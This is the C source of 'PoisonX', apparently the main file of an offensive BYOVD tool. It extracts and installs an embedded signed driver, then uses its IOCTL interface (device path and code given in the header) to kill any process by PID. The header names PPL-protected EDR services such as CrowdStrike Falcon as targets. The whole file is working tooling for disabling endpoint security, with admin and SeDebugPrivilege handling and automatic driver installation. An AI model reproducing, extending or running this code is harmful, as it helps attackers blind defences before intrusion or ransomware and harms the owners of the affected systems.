/*
 * PoisonX - PP/PPL Process Termination via GUID Device Driver
 * 
 * kernel-mode process killer discovered during BYOVD research. 
 * Uses a signed Microsoft driver (PoisonX.sys) that exposes an IOCTL 
 * interface capable of terminating any process including PPL-protected 
 * EDR services like CrowdStrike Falcon.
 * 
 * Device path	\\.\{F8284233-48F4-4680-ADDD-F8284233}
 * IOCTL	0x22E010
 * Signer	Microsoft Windows Hardware Compatibility Publisher
 * Sign date	2025-03-25
 *
 * Coded by Eleven Red Pandas
 * GitHub: https://github.com/oxfemale
 * X: https://x.com/bytecodevm
*/

#include <windows.h>
#include "log.h"
#include "service.h"
#include "extract.h"
#include "proclist.h"
#include "admin.h"
#include "poison.h"
#include "banner.h"

// ---------------------------------------------------------------
// Argument parsers
// ---------------------------------------------------------------
static int ParseLogLevel(int argc, WCHAR* argv[])
{
    for (int i = 1; i < argc - 1; ++i)
        if (lstrcmpiW(argv[i], L"--log-level") == 0)
        {
            WCHAR* v = argv[i + 1];
            if (v[0] >= L'0' && v[0] <= L'3' && v[1] == L'\0')
                return (int)(v[0] - L'0');
            return -1;
        }
    return LOG_LEVEL_INFO;
}

static const WCHAR* ParseLogFile(int argc, WCHAR* argv[])
{
    for (int i = 1; i < argc - 1; ++i)
        if (lstrcmpiW(argv[i], L"--write-log") == 0)
            return argv[i + 1];
    return NULL;
}

static int ParseExtractIndex(int argc, WCHAR* argv[])
{
    for (int i = 1; i < argc - 1; ++i)
        if (lstrcmpiW(argv[i], L"--extract") == 0)
        {
            WCHAR* val = argv[i + 1];
            int    result = 0;
            BOOL   hasDigit = FALSE;
            for (WCHAR* p = val; *p; ++p)
            {
                if (*p < L'0' || *p > L'9') return -1;
                result = result * 10 + (int)(*p - L'0');
                hasDigit = TRUE;
            }
            return hasDigit ? result : -1;
        }
    return 0;
}

// Returns the parsed PID or -1 on error, 0 if flag absent
static int ParsePoisonPid(int argc, WCHAR* argv[])
{
    for (int i = 1; i < argc - 1; ++i)
        if (lstrcmpiW(argv[i], L"--poison-pid") == 0)
        {
            WCHAR* val = argv[i + 1];
            int    result = 0;
            BOOL   hasDigit = FALSE;
            for (WCHAR* p = val; *p; ++p)
            {
                if (*p < L'0' || *p > L'9') return -1;
                result = result * 10 + (int)(*p - L'0');
                hasDigit = TRUE;
            }
            return hasDigit ? result : -1;
        }
    return 0;
}

// ---------------------------------------------------------------
static void PrintUsage(void)
{
    // Banner is printed at startup — no need to repeat it here
    LogMinimal(L"Usage:");
    LogMinimal(L"  PoisonX.exe --driver-install   <driver_name>     [options]");
    LogMinimal(L"  PoisonX.exe --driver-uninstall <driver_name>     [options]");
    LogMinimal(L"  PoisonX.exe --extract          <resource_number> [options]");
    LogMinimal(L"  PoisonX.exe --pid-list                           [options]");
    LogMinimal(L"  PoisonX.exe --poison-pid       <pid>             [options]");
    LogMinimal(L"");
    LogMinimal(L"Options:");
    LogMinimal(L"  --log-level <0-3>    0=minimal 1=info(default) 2=errors 3=verbose");
    LogMinimal(L"  --write-log <file>   Mirror all output to a UTF-8 log file");
    LogMinimal(L"");
    LogMinimal(L"Resource numbers:");
    WCHAR line[256];
    for (int i = 0; i < g_count; ++i)
    {
        wsprintfW(line, L"  %d  ->  %s  (id=%d)", i + 1, g_names[i], g_ids[i]);
        LogMinimal(line);
    }
}

// ---------------------------------------------------------------
static BOOL HandleExtract(int index)
{
    if (index < 1 || index > g_count)
    {
        LogErrorMsg(L"--extract: resource number %d is out of range (1-%d)",
            index, g_count);
        return FALSE;
    }
    int i = index - 1;
    LogInfo(L"Extracting resource %d/%d: id=%d  name=%s",
        index, g_count, g_ids[i], g_names[i]);
    return ExtractResource(g_ids[i], g_names[i]);
}

// ---------------------------------------------------------------
int wmain(int argc, WCHAR* argv[])
{
    AttachConsole(ATTACH_PARENT_PROCESS);

    // --- Parse log settings before any output ---
    int level = ParseLogLevel(argc, argv);
    if (level < 0)
    {
        LogInit(LOG_LEVEL_INFO, NULL);
        LogErrorMsg(L"Invalid --log-level value. Allowed: 0, 1, 2, 3.");
        return 1;
    }
    const WCHAR* logFile = ParseLogFile(argc, argv);
    LogInit(level, logFile);

    PrintBanner();

    if (logFile)
        LogVerbose(L"Log file: %s", logFile);
    LogVerbose(L"Log level: %d", level);

    // -------------------------------------------------------
     // Admin check — mandatory for all operations
     // -------------------------------------------------------
    if (!IsRunningAsAdmin())
    {
        LogMinimal(L"This tool requires administrator privileges. Exiting.");
        LogClose();
        return 1;
    }
    LogVerbose(L"Running as administrator: confirmed");

    // Attempt to acquire SeDebugPrivilege — non-fatal if unavailable
    if (!EnableDebugPrivilege())
        LogVerbose(L"SeDebugPrivilege not available, continuing without it");
    else
        LogVerbose(L"SeDebugPrivilege acquired");

    LogVerbose(L"Running as administrator: confirmed");

    // Attempt to acquire SeDebugPrivilege for broader process access
    EnableDebugPrivilege();

    // -------------------------------------------------------
    if (argc < 2)
    {
        PrintUsage();
        LogClose();
        return 1;
    }

    const WCHAR* flag = argv[1];
    int          ret = 0;

    // -------------------------------------------------------
    if (lstrcmpiW(flag, L"--driver-install") == 0)
    {
        if (argc < 3) { LogErrorMsg(L"--driver-install requires <driver_name>"); ret = 1; }
        else          ret = DriverInstall(argv[2]) ? 0 : 1;
    }
    // -------------------------------------------------------
    else if (lstrcmpiW(flag, L"--driver-uninstall") == 0)
    {
        if (argc < 3) { LogErrorMsg(L"--driver-uninstall requires <driver_name>"); ret = 1; }
        else          ret = DriverUninstall(argv[2]) ? 0 : 1;
    }
    // -------------------------------------------------------
    else if (lstrcmpiW(flag, L"--extract") == 0)
    {
        int idx = ParseExtractIndex(argc, argv);
        if (idx == 0) { LogErrorMsg(L"--extract requires <resource_number>"); PrintUsage(); ret = 1; }
        else if (idx < 0) { LogErrorMsg(L"--extract: invalid number '%s'", argv[2]); ret = 1; }
        else ret = HandleExtract(idx) ? 0 : 1;
    }
    // -------------------------------------------------------
    else if (lstrcmpiW(flag, L"--pid-list") == 0)
    {
        PrintProcessList();
    }
    // -------------------------------------------------------
    else if (lstrcmpiW(flag, L"--poison-pid") == 0)
    {
        int pid = ParsePoisonPid(argc, argv);
        if (pid == 0) { LogErrorMsg(L"--poison-pid requires <pid>"); ret = 1; }
        else if (pid < 0) { LogErrorMsg(L"--poison-pid: invalid PID '%s'", argv[2]); ret = 1; }
        else {
            if (!ProcessExists(pid)) {
                LogErrorMsg(L"ERROR: Proccess PID %d don't exists!", pid);
                return 1;
            }
            else {
                LogErrorMsg(L"Proccess PID %d exists and run.", pid);
            }
            for (int i = 0; i < g_count; ++i)
            {
                if (TryOpenDriver() == 0) {
                    LogErrorMsg(L"Failed to open driver. Make sure it is installed and running.");
                    LogVerbose(L"Try auto installation of the driver...");
                    ret = HandleExtract(i+1);
                    if (ret == 1) {
                        LogVerbose(L"Extracted driver successfully, attempting installation...");
                        //WCHAR* TryDrv = (WCHAR*)g_names[0];
                        ret = DriverInstall(g_names_try[i]) ? 0 : 1;
                        if (ret == 0) {
                            LogVerbose(L"Driver installed successfully, proceeding to poison PID %d", pid);
                            ret = PoisonPid(pid) ? 0 : 1;
                            return ret;
                        }
                        else {
                            LogErrorMsg(L"Driver installation failed. Cannot proceed with poisoning.");
                            //return 1;
                        }
                    }
                    else {
                        LogErrorMsg(L"Failed to extract driver. Cannot proceed with installation.");
                        //return 1;
                    }
                }
                else {
                    LogVerbose(L"Driver is accessible, proceeding to poison PID %d", pid);
                    ret = PoisonPid(pid) ? 0 : 1;
                    return ret;
                }
                //return 0;
            }            
        }
    }
    // -------------------------------------------------------
    else
    {
        LogErrorMsg(L"Unknown flag: %s", flag);
        PrintUsage();
        ret = 1;
    }

    LogClose();
    return ret;
}